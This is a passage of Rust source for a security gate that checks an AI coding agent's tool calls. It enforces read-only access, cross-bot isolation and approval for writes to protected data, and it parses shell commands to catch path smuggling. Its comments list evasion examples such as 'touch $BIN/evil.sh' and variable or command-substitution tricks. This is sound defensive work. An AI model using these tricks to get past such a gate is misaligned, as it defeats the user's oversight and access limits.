            let effective_cwd = cd_dir.as_deref().unwrap_or(original_cwd);
            if !is_read_only_bash_command_for_bot(raw_cmd, effective_cwd, &bot.bot_dir) {
                return GateDecision::Block(
                    "Space Maintainer Bot has read-only access to the workspace and may only run strictly read-only shell commands (e.g., ls, find, rg, grep, git status/log/diff, read-only pipelines, or explicitly allowlisted scripts in its own bin/). Delegate code changes, builds, or tests to a coding session via `space_sessions`."
                        .to_string(),
                );
            }
            let Some(path_args) = extract_read_only_bash_path_args(raw_cmd) else {
                return GateDecision::Block(
                    "Space Maintainer Bot has read-only access to the workspace and may only run strictly read-only shell commands (e.g., ls, find, rg, grep, git status/log/diff). Delegate code changes, builds, or tests to a coding session via `space_sessions`."
                        .to_string(),
                );
            };
            let access_mode = if read_only_cmd_has_recursive_traversal(raw_cmd) {
                AccessMode::TraverseDir
            } else {
                AccessMode::ReadFile
            };
            let resolved_cwd = canonical_dir(effective_cwd);
            if is_other_space_or_bot_path_with_mode(store, bot, &resolved_cwd, access_mode) {
                return GateDecision::Block(
                    "Access denied: Space Maintainer Bot cannot access files belonging to other spaces or bots."
                        .to_string(),
                );
            }
            let from_cd_dir = path_args
                .into_iter()
                .chain(extract_path_candidates(raw_cmd, store.data_dir()))
                .chain(windows_backslash_readings(raw_cmd))
                .map(|t| (t, effective_cwd));
            // With a leading `cd`, also read the whole command from the original cwd.
            let from_original: Vec<(String, &Path)> = if cd_dir.is_some() {
                extract_path_candidates(full_cmd, store.data_dir())
                    .into_iter()
                    .chain(windows_backslash_readings(full_cmd))
                    .map(|t| (t, original_cwd))
                    .collect()
            } else {
                Vec::new()
            };
            for (token, base) in from_cd_dir.chain(from_original) {
                let candidate = resolve_path(base, &token);
                if is_other_space_or_bot_path_with_mode(store, bot, &candidate, access_mode) {
                    return GateDecision::Block(unresolvable_block_reason(&token, &candidate).unwrap_or_else(|| {
                        "Access denied: Space Maintainer Bot cannot access files belonging to other spaces or bots."
                            .to_string()
                    }));
                }
            }
            GateDecision::Allow
        }
        _ => GateDecision::Allow,
    }
}

/// Evaluates a tool call for a regular coding session (or non-maintainer bot), enforcing
/// write protection on `<data_dir>` (`~/.ti`).
fn evaluate_regular_session_tool_call(
    store: &SessionStore,
    session_id: &str,
    gate_dir: &Path,
    tool_name: &str,
    tool_input: &Value,
    effective_cwd: &Path,
) -> GateDecision {
    if let Some(decision) = unparsed_tool_decision(tool_name) {
        return decision;
    }
    let lower = tool_name.to_ascii_lowercase();
    match lower.as_str() {
        "write" | "edit" | "multiedit" | "notebookedit" => {
            let Some(path_str) = extract_file_mutation_path(tool_input) else {
                return GateDecision::Block(format!(
                    "Missing target path for '{tool_name}'; blocking tool call."
                ));
            };
            // Tool paths are literal (never shell patterns): resolve every component, including
            // names like `[h]` or `a*`, through existing symlinks.
            let resolved = resolve_literal_path(effective_cwd, path_str);
            if is_within_dir(&resolved, gate_dir) {
                return GateDecision::Block(
                    "Modifying Horsie security gate files is not permitted.".to_string(),
                );
            }
            if let Some(block) = git_root_block(&resolved, GitRootUse::WriteTarget)
                .or_else(|| git_bash_config_block(store, &resolved))
            {
                return block;
            }
            if let Some(reason) =
                check_protected_ti_data_path_ref(store, session_id, &PathRef::literal(resolved))
            {
                return GateDecision::RequireApproval(reason);
            }
            GateDecision::Allow
        }
        "read" => {
            if let Some(path_str) = extract_read_path(tool_input) {
                let resolved = resolve_literal_path(effective_cwd, path_str);
                if is_foreign_bot_bin_path(store, session_id, &resolved) {
                    return GateDecision::Block(format!(
                        "Access denied: cannot read or inspect another bot's `bin/` directory ('{}').",
                        resolved.display()
                    ));
                }
            }
            GateDecision::Allow
        }
        "glob" | "grep" => {
            let resolved = extract_read_path(tool_input)
                .map(|p| resolve_literal_path(effective_cwd, p))
                .unwrap_or_else(|| canonical_dir(effective_cwd));
            if is_foreign_bot_bin_or_ancestor_path(
                store,
                session_id,
                &resolved,
                AccessMode::TraverseDir,
            ) {
                return GateDecision::Block(format!(
                    "Access denied: cannot search or traverse directory containing another bot's `bin/` ('{}').",
                    resolved.display()
                ));
            }
            GateDecision::Allow
        }
        "bash" => {
            let Some(raw_cmd) = tool_input.get("command").and_then(Value::as_str) else {
                return GateDecision::Block(
                    "Missing required argument 'command' for Bash; blocking tool call.".to_string(),
                );
            };
            evaluate_regular_session_bash(store, session_id, gate_dir, raw_cmd, effective_cwd)
        }
        _ => GateDecision::Allow,
    }
}

/// Returns `Some(reason)` if `resolved` is a protected path inside Ti's `<data_dir>` that
/// `session_id` is NOT allowed to mutate without explicit user approval.
pub(crate) fn check_protected_ti_data_path(
    store: &SessionStore,
    session_id: &str,
    resolved: &Path,
) -> Option<String> {
    check_protected_ti_data_path_ref(store, session_id, &path_ref_from_resolved(resolved))
}

/// [`check_protected_ti_data_path`] for an already-classified [`PathRef`]. Glob/brace patterns
/// are checked both as patterns and against EVERY real filesystem match (so a pattern matching
/// a symlink into `<data_dir>` is caught).
fn check_protected_ti_data_path_ref(
    store: &SessionStore,
    session_id: &str,
    path_ref: &PathRef,
) -> Option<String> {
    if path_ref.has_glob_or_brace() {
        for expansion in path_ref.expansions() {
            if let Some(reason) = check_protected_ti_data_path_inner(
                store,
                session_id,
                &PathRef::literal(expansion.clone()),
            ) {
                return Some(reason);
            }
        }
    }
    check_protected_ti_data_path_inner(store, session_id, path_ref)
}

fn check_protected_ti_data_path_inner(
    store: &SessionStore,
    session_id: &str,
    path_ref: &PathRef,
) -> Option<String> {
    let resolved = path_ref.as_path();
    let data_dir = canonical_dir(store.data_dir());
    if !path_ref.could_reach(&data_dir) {
        return None;
    }

    // Non-maintainer bot (e.g., legacy extra bot): may write its own bot_dir (except hooks,
    // bin/, readonly-bin.json, and non-custom plugins), and nothing else inside data_dir.
    if let Ok(Some(bot)) = store.get_bot_by_session_id(session_id) {
        if is_bot_readonly_bin_protected_path(resolved, &bot.bot_dir) {
            return Some(format!(
                "Modifying bot bin/ or readonly-bin.json manifest requires explicit user approval: {}",
                resolved.display()
            ));
        }
        let bot_custom = store.bot_custom_plugins_dir(&bot.id);
        if is_plugin_hooks_target(resolved, Some(&bot_custom), store.data_dir()) {
            return Some(format!(
                "Modifying plugin hooks in Horsie data directory requires approval: {}",
                resolved.display()
            ));
        }
        let bot_plugins = store.bot_plugins_dir(&bot.id);
        if path_ref.strictly_within(&bot.bot_dir)
            && (!path_ref.could_reach(&bot_plugins)
                || (!path_ref.has_glob_or_brace()
                    && is_within_own_custom_plugins_safe_subdir(resolved, &bot_custom)))
        {
            return None;
        }
        return Some(format!(
            "Modifying protected Horsie data path '{}' requires explicit user approval.",
            resolved.display()
        ));
    }

    // Regular coding session (or subagent) scoped to a space via its resolved identity. A
    // legacy-bot subagent (`LegacyBotOnly`) never inherits its row's (root) space.
    let coding_space_id = store
        .resolve_session_identity(session_id)
        .ok()
        .flatten()
        .and_then(|identity| match identity.caller_scope() {
            horsie_core::CallerScope::SpaceCoding { space_id } => Some(space_id),
            _ => None,
        });
    if let Some(space_id) = coding_space_id {
        let own_custom = store.space_custom_plugins_dir(&space_id);
        if is_plugin_hooks_target(resolved, Some(&own_custom), store.data_dir()) {
            return Some(format!(
                "Modifying plugin hooks in Horsie data directory requires approval: {}",
                resolved.display()
            ));
        }

        // 1. Own workspace (<data_dir>/workspaces/<space_id>/...)
        let own_workspace = store.workspace_dir(&space_id);
        if path_ref.strictly_within(&own_workspace) {
            return None;
        }
        // 2. Own space memory (<data_dir>/spaces/<space_id>/memory/...)
        let own_space_mem = store.space_memory_dir(&space_id);
        if path_ref.strictly_within(&own_space_mem) {
            return None;
        }
        // 3. Own space custom plugins safe subdirs (skills/, agents/)
        if !path_ref.has_glob_or_brace()
            && is_within_own_custom_plugins_safe_subdir(resolved, &own_custom)
        {
            return None;
        }
        // 4. Own session attachments (<data_dir>/attachments/<session_id>/...)
        if !session_id.is_empty()
            && !session_id.contains('/')
            && !session_id.contains('\\')
            && !session_id.contains("..")
        {
            let own_attachments = store.session_attachments_dir(session_id);
            if path_ref.strictly_within(&own_attachments) {
                return None;
            }
        }
    }

    Some(format!(
        "Modifying protected Horsie data path '{}' requires explicit user approval.",
        resolved.display()
    ))
}

/// Evaluates a `Bash` tool call for a regular coding session (or non-maintainer bot), enforcing
/// write protection on `<data_dir>` while avoiding false positives on:
/// 1. Read-only references to protected paths (e.g. `BIN=<protected>; [ -d $BIN ]; ls $BIN`),
///    while still blocking any mutating use of tracked variables (e.g. `touch $BIN/evil.sh`,
///    `echo x > $BIN/evil.sh`, `curl -o $BIN/evil.sh ...`).
/// 2. Safe `/dev/null` sinks (`-o /dev/null`, `--output /dev/null`, `>/dev/null`, `2>/dev/null`).
/// 3. Relative paths resolved after `cd` / `pushd` / `popd` segments in the same command.
fn evaluate_regular_session_bash(
    store: &SessionStore,
    session_id: &str,
    gate_dir: &Path,
    raw_cmd: &str,
    effective_cwd: &Path,
) -> GateDecision {
    if raw_cmd.trim().is_empty() {
        return GateDecision::Allow;
    }

    // Fast path: strictly read-only commands cannot mutate Ti state,
    // but must still be blocked from accessing another space's bot or root bot `bin/`
    // (including backslash-escaped paths, globs, and recursive traversal of ancestor dirs).
    if is_read_only_bash_command(raw_cmd, effective_cwd) {
        let access_mode = if read_only_cmd_has_recursive_traversal(raw_cmd) {
            AccessMode::TraverseDir
        } else {
            AccessMode::ReadFile
        };
        let resolved_cwd = canonical_dir(effective_cwd);
        if is_foreign_bot_bin_or_ancestor_path(store, session_id, &resolved_cwd, access_mode) {
            return GateDecision::Block(format!(
                "Access denied: cannot access another bot's directory or `bin/` ('{}').",
                resolved_cwd.display()
            ));
        }
        let ro_path_args = extract_read_only_bash_path_args(raw_cmd).unwrap_or_default();
        for token in ro_path_args
            .into_iter()
            .chain(extract_path_candidates(raw_cmd, store.data_dir()))
            .chain(windows_backslash_readings(raw_cmd))
        {
            let candidate = resolve_path(effective_cwd, &token);
            if is_foreign_bot_bin_or_ancestor_path(store, session_id, &candidate, access_mode) {
                return GateDecision::Block(unresolvable_block_reason(&token, &candidate).unwrap_or_else(|| format!(
                    "Access denied: cannot access another bot's directory or `bin/` ('{}').",
                    candidate.display()
                )));
            }
        }
        return GateDecision::Allow;
    }

    let home = std::env::var("HOME")
        .or_else(|_| std::env::var("USERPROFILE"))
        .unwrap_or_default();
    let data_dir_str = store.data_dir().to_string_lossy().to_string();

    let initial_cwd = canonical_dir(effective_cwd);
    let mut vars: HashMap<String, Vec<String>> = HashMap::new();
    let mut exported_var_names: HashSet<String> = HashSet::new();
    let mut exported_protected: Option<GateDecision> = None;

    evaluate_regular_session_bash_inner(
        store,
        session_id,
        gate_dir,
        raw_cmd,
        &[initial_cwd],
        false,
        &mut vars,
        &mut exported_var_names,
        &mut exported_protected,
        &home,
        &data_dir_str,
        0,
        None,
    )
}

const MAX_CMD_SUBST_DEPTH: usize = 4;

#[allow(clippy::too_many_arguments)]
fn evaluate_regular_session_bash_inner(
    store: &SessionStore,
    session_id: &str,
    gate_dir: &Path,
    raw_cmd: &str,
    initial_cwds: &[PathBuf],
    initial_unknown_cwd: bool,
    vars: &mut HashMap<String, Vec<String>>,
    exported_var_names: &mut HashSet<String>,
    exported_protected: &mut Option<GateDecision>,
    home: &str,
    data_dir_str: &str,
    depth: usize,
    mut leaked_candidates_out: Option<&mut Vec<String>>,
) -> GateDecision {
    if raw_cmd.trim().is_empty() {
        return GateDecision::Allow;
    }

    let statements = split_shell_statements(raw_cmd);
    let initial_cwd = initial_cwds
        .first()
        .cloned()
        .unwrap_or_else(|| PathBuf::from("/"));
    let mut active_cwds: Vec<PathBuf> = initial_cwds.to_vec();
    let mut and_chain_state: Option<CwdState> = None;
    let mut prev_cwds: Option<Vec<PathBuf>> = None;
    let mut dir_stack: Vec<Vec<PathBuf>> = Vec::new();
    let mut unknown_cwd = initial_unknown_cwd;
    let mut pre_cd_state_for_or: Option<CwdState> = None;
    let mut safe_loop_vars: HashMap<String, Vec<String>> = HashMap::new();
    let mut loop_var_stack: Vec<Option<String>> = Vec::new();
    let mut ifs_modified = false;
    let mut brace_depth: usize = 0;
    let mut compound_depth: usize = 0;
    let mut command_namespace_tainted = false;
    // `CDPATH` (assigned/exported in this command, tracked, or inherited) makes relative `cd`
    // targets resolve against arbitrary directories.
    let cdpath_active = raw_cmd.contains("CDPATH")
        || vars.contains_key("CDPATH")
        || std::env::var_os("CDPATH").is_some_and(|v| !v.is_empty());
    // Set once any earlier statement could remove/rename directories or change permissions
    // (anything other than read-only, `cd`, or plain file-creating stages); afterwards a `cd`
    // into a currently-existing directory is no longer assumed to succeed.
    let mut cwd_destabilized = false;
    // Set when an untrackable `${...=...}` assignment was seen: later mutating statements that
    // use any `$` expansion fail closed.
    let mut untracked_param_assign = false;
    // For each statement, whether its whole `&&`/`||` list is backgrounded with `&`.
    let list_backgrounded: Vec<bool> = (0..statements.len())
        .map(|i| {
            let mut j = i;
            while j + 1 < statements.len()
                && matches!(statements[j + 1].preceded_by, ListSep::And | ListSep::Or)
            {
                j += 1;
            }
            statements[j].backgrounded
        })
        .collect();

    for (stmt_idx, stmt) in statements.into_iter().enumerate() {
        let was_in_compound_or_group_before = brace_depth > 0 || compound_depth > 0;
        // A conditional (`&&` / `||`) statement may be skipped entirely, so the cwd state after
        // it is the JOIN of the state before it and the state it produces.
        let mut saved_global_state: Option<CwdState> = None;
        // Set-valued Chdir semantics:
        // - Along an unbroken `&&` chain outside compound/brace groups, `and_chain_state`
        //   tracks the exact cwd if the preceding `cd` succeeded (because `&&` only runs on
        //   success).
        // - In `cd <dir> || <fallback>`, `<fallback>` runs only when `cd` fails (pre-`cd` cwd).
        // - On `;` / `\n` / `&` (or inside compound/brace groups), `cd` may have failed or been
        //   skipped, so we fall back to the set-valued join `active_cwds` (never dropping prior
        //   cwds).
        // Every `&&` / `||` statement may be skipped (its left side may fail / succeed), except
        // an `&&` statement directly following a `cd` that is certain to succeed.
        let chain_is_certain = stmt.preceded_by == ListSep::And
            && !was_in_compound_or_group_before
            && and_chain_state.as_ref().is_some_and(|c| c.certain);
        if matches!(stmt.preceded_by, ListSep::And | ListSep::Or) && !chain_is_certain {
            saved_global_state = Some(CwdState {
                cwds: active_cwds.clone(),
                unknown: unknown_cwd,
                prev: prev_cwds.clone(),
                certain: false,
            });
        }
        let (stmt_cwds, stmt_unknown_cwd): (Vec<PathBuf>, bool) = match stmt.preceded_by {
            ListSep::And if !was_in_compound_or_group_before => {
                if let Some(chain) = and_chain_state.clone() {
                    // `cd -` along the chain sees the OLDPWD set by the successful `cd`.
                    prev_cwds = chain.prev;
                    (chain.cwds, chain.unknown)
                } else {
                    (active_cwds.clone(), unknown_cwd)
                }
            }
            ListSep::Or => {
                and_chain_state = None;
                if let Some(pre) = pre_cd_state_for_or.clone() {
                    // A failed `cd` leaves OLDPWD unchanged.
                    prev_cwds = pre.prev;
                    (pre.cwds, pre.unknown)
                } else {
                    (active_cwds.clone(), unknown_cwd)
                }
            }
            _ => {
                and_chain_state = None;
                (active_cwds.clone(), unknown_cwd)
            }
        };

        // `${VAR:=val}` / `${VAR=val}` assign `VAR` as a side effect of expansion, even inside
        // read-only builtins (`: ${T:=<path>}`) or arguments, so record them for EVERY statement
        // before classification (also covering uses within the same statement).
        let (param_assigns, param_assign_untracked) = extract_param_assignments(&stmt.raw);
        for (name, rhs) in param_assigns {
            if name == "IFS" {
                ifs_modified = true;
            }
            safe_loop_vars.remove(&name);
            record_var_values(vars, &name, &rhs, home, data_dir_str);
        }
        if param_assign_untracked {
            // Indirect/special assignments (`${!ref:=x}`) cannot be tracked: invalidate loop
            // variable proofs and treat the namespace as tainted.
            safe_loop_vars.clear();
            command_namespace_tainted = true;
            untracked_param_assign = true;
        }

        // Cross-space / root-bot `bin/` isolation applies to ALL statements (both read-only
        // references and executions), including parent-dir traversal (`bots/`, `bots/<other>`)
        // and bare tokens like `bin` when `cwd` is under `bots/`.
        let bots_root = canonical_dir(store.bots_dir());
        for cwd in &stmt_cwds {
            if is_foreign_bot_bin_or_parent_path(store, session_id, cwd) {
                return GateDecision::Block(format!(
                    "Access denied: cannot access another bot's directory or `bin/` ('{}').",
                    cwd.display()
                ));
            }
        }

        // Pre-analyze pipe stages, expanding safe `$(...)` command substitutions recursively.
        struct AnalyzedStage {
            parsed: ParsedStage,
            leaked_from_subst: Vec<String>,
            has_subst: bool,
        }

        let mut analyzed_stages: Option<Vec<AnalyzedStage>> = match &stmt.pipe_stages {
            None => None,
            Some(stages) => {
                let mut list = Vec::with_capacity(stages.len());
                let mut ok = true;
                for stage in stages {
                    if let Some((sanitized, substs)) = extract_command_substitutions(stage) {
                        let mut leaked_from_subst = Vec::new();
                        if !substs.is_empty() {
                            if depth >= MAX_CMD_SUBST_DEPTH {
                                ok = false;
                                break;
                            }
                            for sub in &substs {
                                let mut sub_vars = vars.clone();
                                let mut sub_exported_names = exported_var_names.clone();
                                let mut sub_exported_protected = exported_protected.clone();
                                let sub_decision = evaluate_regular_session_bash_inner(
                                    store,
                                    session_id,
                                    gate_dir,
                                    sub,
                                    &stmt_cwds,
                                    stmt_unknown_cwd,
                                    &mut sub_vars,
                                    &mut sub_exported_names,
                                    &mut sub_exported_protected,
                                    home,
                                    data_dir_str,
                                    depth + 1,
                                    Some(&mut leaked_from_subst),
                                );
                                if sub_decision != GateDecision::Allow {
                                    return sub_decision;
                                }
                            }
                        }
                        let parsed = parse_shell_stage(&sanitized);
                        if parsed.has_dynamic_exec {
                            ok = false;
                            break;
                        }
                        list.push(AnalyzedStage {
                            parsed,
                            leaked_from_subst,
                            has_subst: !substs.is_empty(),
                        });
                    } else {
                        ok = false;
                        break;
                    }
                }
                if ok { Some(list) } else { None }
            }
        };

        // Windows: `cmd /c ...`, `powershell -c ...` and friends run commands the gate can't
        // parse, so they are blocked like Claude Code's PowerShell tool (#HorsieDev/214).
        if cfg!(windows) {
            let parsed_hit = analyzed_stages.as_ref().and_then(|stages| {
                stages.iter().find_map(|st| {
                    windows_unparsed_shell_in_stage(&st.parsed, vars, home, data_dir_str)
                })
            });
            if let Some(program) =
                parsed_hit.or_else(|| {
                    // Statements the gate couldn't parse: any mention counts.
                    analyzed_stages
                        .is_none()
                        .then(|| windows_unparsed_shell_in_text(&stmt.raw))
                        .flatten()
                })
            {
                return windows_unparsed_shell_block(&program);
            }
        }

        let mut next_pre_cd_for_or: Option<CwdState> = None;
        let was_in_compound_or_group = brace_depth > 0 || compound_depth > 0;
        // Whether this statement could remove/rename directories or change permissions.
        let mut stmt_destabilizes_cwd = analyzed_stages.is_none();
        let mut stmt_touched_compound = false;
        let mut stmt_has_recursive_traversal = false;
        let is_mutating = match &analyzed_stages {
            None => {
                // Fail-closed on parse errors / unbalanced quotes / complex constructs:
                // invalidate tracked loop variables and taint command namespace (covers
                // `name() { ... }` function definitions, subshells, unquoted heredocs, etc.).
                safe_loop_vars.clear();
                command_namespace_tainted = true;
                stmt_has_recursive_traversal = true;
                if stmt.raw.contains("IFS") {
                    ifs_modified = true;
                }
                true
            }
            Some(stages) if stages.is_empty() => false,
            Some(stages) => {
                let single_stage = stages.len() == 1;
                let mut all_read_only = true;
                let classify_ctx = StageClassifyCtx {
                    store,
                    session_id,
                    gate_dir,
                    stmt_cwds: &stmt_cwds,
                    stmt_unknown_cwd,
                    home,
                    data_dir_str,
                };
                for (stage_idx, st) in stages.iter().enumerate() {
                    if update_compound_nesting(&st.parsed, &mut brace_depth, &mut compound_depth) {
                        stmt_touched_compound = true;
                    }
                    if stage_taints_command_namespace(&st.parsed) {
                        command_namespace_tainted = true;
                    }
                    if let Some(prog) = st.parsed.words.first() {
                        let args: Vec<&str> = st.parsed.words[1..]
                            .iter()
                            .map(|w| w.text.as_str())
                            .collect();
                        if is_recursive_traversal_command(&prog.text, &args) {
                            stmt_has_recursive_traversal = true;
                        }
                    }
                    if !st.leaked_from_subst.is_empty() {
                        record_subst_leaked_vars(
                            &st.parsed,
                            &st.leaked_from_subst,
                            vars,
                            &mut safe_loop_vars,
                            &mut ifs_modified,
                            home,
                            data_dir_str,
                        );
                    }
                    match classify_and_track_stage(
                        &st.parsed,
                        stage_idx,
                        st.has_subst,
                        &classify_ctx,
                        vars,
                        &mut safe_loop_vars,
                        &mut loop_var_stack,
                        &mut ifs_modified,
                        exported_var_names,
                    ) {
                        StageOutcome::ReadOnly => {
                            if st.has_subst {
                                stmt_destabilizes_cwd = true;
                            }
                        }
                        StageOutcome::Cd(action) => {
                            if st.has_subst {
                                stmt_destabilizes_cwd = true;
                            }
                            if single_stage {
                                let old_state = CwdState {
                                    cwds: stmt_cwds.clone(),
                                    unknown: stmt_unknown_cwd,
                                    prev: prev_cwds.clone(),
                                    certain: false,
                                };
                                // A synchronous, top-level `cd` into a directory that exists
                                // now succeeds unless an earlier statement could have removed
                                // it or changed its permissions.
                                let assume_success = !cwd_destabilized
                                    && !list_backgrounded[stmt_idx]
                                    && !was_in_compound_or_group
                                    && !stmt_touched_compound
                                    && brace_depth == 0
                                    && compound_depth == 0;
                                let cd_success_state = apply_cd_action(
                                    action,
                                    &stmt_cwds,
                                    stmt_unknown_cwd,
                                    &initial_cwd,
                                    &mut active_cwds,
                                    &mut prev_cwds,
                                    &mut dir_stack,
                                    &mut unknown_cwd,
                                    &CdEnv {
                                        vars,
                                        home,
                                        data_dir_str,
                                        cdpath_active,
                                        assume_success,
                                    },
                                );
                                next_pre_cd_for_or = Some(old_state);
                                // In `A || cd X && B`, `B` also runs when `A` succeeded
                                // and `cd` was skipped, so only `cd`s that are not the
                                // right-hand side of `||` yield an exact `&&` chain state.
                                and_chain_state = if stmt.preceded_by == ListSep::Or
                                    || was_in_compound_or_group
                                    || stmt_touched_compound
                                    || brace_depth > 0
                                    || compound_depth > 0
                                {
                                    None
                                } else {
                                    Some(cd_success_state)
                                };
                            }
                        }
                        StageOutcome::Mutating => {
                            if st.has_subst || !stage_cannot_remove_dirs(&st.parsed) {
                                stmt_destabilizes_cwd = true;
                            }
                            // Any mutating statement (e.g. `read`, `printf -v`, `mapfile`,
                            // `unset`, `eval`, etc.) may mutate shell variables even before
                            // `cd <own_bin>`, so invalidate all tracked safe loop variables.
                            safe_loop_vars.clear();
                            if stmt.raw.contains("IFS") {
                                ifs_modified = true;
                            }
                            all_read_only = false;
                        }
                    }
                }
                !all_read_only
            }
        };

        let stmt_set_chain_state = next_pre_cd_for_or.is_some();
        pre_cd_state_for_or = next_pre_cd_for_or;
        if !stmt_set_chain_state {
            // Any non-`cd` statement in the `&&` chain may fail, so the next `&&` statement
            // may be skipped.
            if let Some(chain) = and_chain_state.as_mut() {
                chain.certain = false;
            }
        }
        if stmt_destabilizes_cwd {
            cwd_destabilized = true;
        }
        if let Some(saved) = saved_global_state.take() {
            // The conditional statement may have been skipped: join with the prior state.
            for cwd in saved.cwds {
                if !active_cwds.contains(&cwd) {
                    if active_cwds.len() < MAX_TRACKED_CWDS {
                        active_cwds.push(cwd);
                    } else {
                        unknown_cwd = true;
                    }
                }
            }
            unknown_cwd |= saved.unknown;
            prev_cwds = join_prev_cwds(saved.prev, prev_cwds.take());
        }

        // Record whether any `export`ed variable (including previously bare-exported vars
        // assigned later, e.g. `export BIN; BIN=<protected>; python3 -c ...`) holds a
        // protected or gate path.
        if exported_protected.is_none() && !exported_var_names.is_empty() {
            for var_name in exported_var_names.iter() {
                if let Some(vals) = vars.get(var_name) {
                    for val in vals {
                        for cwd in &stmt_cwds {
                            let resolved = resolve_path(cwd, val);
                            if could_reach_dir(&resolved, gate_dir) {
                                *exported_protected = Some(GateDecision::Block(
                                    "Modifying Horsie security gate files is not permitted.".to_string(),
                                ));
                                break;
                            }
                            if let Some(reason) =
                                check_protected_ti_data_path(store, session_id, &resolved)
                            {
                                *exported_protected = Some(GateDecision::RequireApproval(reason));
                                break;
                            }
                        }
                        if exported_protected.is_some() {
                            break;
                        }
                    }
                }
                if exported_protected.is_some() {
                    break;
                }
            }
        }

        let mut foreign_check_tokens =
            extract_path_candidates_with_vars(&stmt.raw, store.data_dir(), vars);
        let cwd_in_bots_root = stmt_cwds.iter().any(|cwd| cwd.starts_with(&bots_root));
        if let Some(stages) = &analyzed_stages {
            for st in stages {
                for w in &st.parsed.words {
                    if !w.text.starts_with('-')
                        && (cwd_in_bots_root
                            || word_has_separator(&w.text)
                            || w.text == "~"
                            || has_glob_or_brace_metachar(&w.text))
                    {
                        foreign_check_tokens.extend(expand_shell_vars(
                            &w.text,
                            vars,
                            home,
                            data_dir_str,
                        ));
                    }
                }
                for r in &st.parsed.redirs {
                    if !r.is_fd_dup && !r.target.is_empty() {
                        foreign_check_tokens.extend(expand_shell_vars(
                            &r.target,
                            vars,
                            home,
                            data_dir_str,
                        ));
                    }
                }
                collect_symlink_target_candidates(
                    &st.parsed,
                    &stmt_cwds,
                    vars,
                    home,
                    data_dir_str,
                    &[store.data_dir(), gate_dir],
                    &mut foreign_check_tokens,
                );
            }
        } else if let Some(stages) = &stmt.pipe_stages {
            for stage in stages {
                let parsed = parse_shell_stage(stage);
                for w in &parsed.words {
                    if !w.text.starts_with('-')
                        && (cwd_in_bots_root
                            || word_has_separator(&w.text)
                            || w.text == "~"
                            || has_glob_or_brace_metachar(&w.text))
                    {
                        foreign_check_tokens.extend(expand_shell_vars(
                            &w.text,
                            vars,
                            home,
                            data_dir_str,
                        ));
                    }
                }
                for r in &parsed.redirs {
                    if !r.is_fd_dup && !r.target.is_empty() {
                        foreign_check_tokens.extend(expand_shell_vars(
                            &r.target,
                            vars,
                            home,
                            data_dir_str,
                        ));
                    }
                }
                collect_symlink_target_candidates(
                    &parsed,
                    &stmt_cwds,
                    vars,
                    home,
                    data_dir_str,
                    &[store.data_dir(), gate_dir],
                    &mut foreign_check_tokens,
                );
            }
        }
        // Windows: also check the backslash-kept reading of every word (see `win_alt`).
        if cfg!(windows) {
            let mut push_alts = |parsed: &ParsedStage| {
                let alts = parsed
                    .words
                    .iter()
                    .filter_map(|w| w.win_alt.as_deref())
                    .chain(parsed.redirs.iter().filter_map(|r| r.target_win_alt.as_deref()));
                for alt in alts {
                    for expanded in expand_shell_vars(alt, vars, home, data_dir_str) {
                        foreign_check_tokens.extend(fs_guided_backslash_reading(&expanded));
                        foreign_check_tokens.push(expanded);
                    }
                }
            };
            if let Some(stages) = &analyzed_stages {
                for st in stages {
                    push_alts(&st.parsed);
                }
            } else if let Some(stages) = &stmt.pipe_stages {
                for stage in stages {
                    push_alts(&parse_shell_stage(stage));
                }
            }
        }
        let foreign_access_mode = if stmt_has_recursive_traversal {
            AccessMode::TraverseDir
        } else {
            AccessMode::ReadFile
        };
        if stmt_has_recursive_traversal {
            for cwd in &stmt_cwds {
                if is_foreign_bot_bin_or_ancestor_path(
                    store,
                    session_id,
                    cwd,
                    AccessMode::TraverseDir,
                ) {
                    return GateDecision::Block(format!(
                        "Access denied: cannot traverse directory containing another bot's `bin/` ('{}').",
                        cwd.display()
                    ));
                }
            }
        }
        for token in foreign_check_tokens {
            for cwd in &stmt_cwds {
                let Some(candidates) = resolve_shell_word(cwd, &token, prev_cwds.as_deref())
                else {
                    if brace_expand_word(&token).is_none() {
                        return GateDecision::RequireApproval(format!(
                            "Brace expansion of '{token}' has too many alternatives to check; running it requires explicit user approval."
                        ));
                    }
                    continue;
                };
                for candidate in candidates {
                    if is_foreign_bot_bin_or_ancestor_path(
                        store,
                        session_id,
                        &candidate,
                        foreign_access_mode,
                    ) {
                        return GateDecision::Block(
                            unresolvable_block_reason(&token, &candidate).unwrap_or_else(|| {
                                format!(
                                    "Access denied: cannot access another bot's directory or `bin/` ('{}').",
                                    candidate.display()
                                )
                            }),
                        );
                    }
                }
            }
        }

        // When evaluating inside `$(...)`, collect any non-own-bin-exec path candidates so
        // parent variable assignments or mutating commands cannot smuggle protected paths
        // (e.g. `X=$(echo <own_bin>); touch "$X/evil.sh"` or `rm $(echo <own_bin>/evil.sh)`).
        if let Some(leaked_out) = leaked_candidates_out.as_deref_mut() {
            match &analyzed_stages {
                Some(stages) => {
                    for st in stages {
                        collect_stage_mutation_path_candidates(
                            store,
                            session_id,
                            &st.parsed,
                            store.data_dir(),
                            &stmt_cwds,
                            vars,
                            home,
                            data_dir_str,
                            false,
                            leaked_out,
                        );
                        leaked_out.extend(st.leaked_from_subst.iter().cloned());
                    }
                }
                None => {
                    leaked_out.extend(extract_path_candidates_with_vars(
                        &stmt.raw,
                        store.data_dir(),
                        vars,
                    ));
                }
            }
        }

        // Windows (N5): after `cd "$X"` the cwd is unknown, so a read of a cwd-relative path,
        // a `\`-rooted one (cwd drive) or a `C:name` (cwd) could be anywhere, including another
        // bot's `bin/`: it needs approval.
        if cfg!(windows) && stmt_unknown_cwd && !is_mutating {
            let cwd_dependent = |w: &str| {
                let b = w.as_bytes();
                let drive_absolute = b.len() >= 3
                    && b[0].is_ascii_alphabetic()
                    && b[1] == b':'
                    && matches!(b[2], b'\\' | b'/');
                !(w.is_empty()
                    || w.starts_with('-')
                    || w.starts_with('/')
                    || w.starts_with('~')
                    || w.starts_with(r"\\")
                    || drive_absolute)
            };
            let reads_relative = match &analyzed_stages {
                None => true,
                Some(stages) => stages.iter().any(|st| {
                    let args: Vec<&str> = st
                        .parsed
                        .words
                        .iter()
                        .skip_while(|w| parse_var_assignment(w).is_some())
                        .skip(1)
                        .map(|w| w.text.as_str())
                        .chain(st.parsed.redirs.iter().filter(|r| !r.is_fd_dup).map(|r| r.target.as_str()))
                        .collect();
                    // No path argument (`ls`, `grep -r x`) reads the unknown cwd itself.
                    let has_path_arg = args.iter().any(|a| !a.starts_with('-'));
                    let is_cd = st.parsed.words.first().is_some_and(|w| w.text == "cd");
                    !is_cd && (!has_path_arg || args.iter().copied().any(cwd_dependent))
                }),
            };
            if reads_relative {
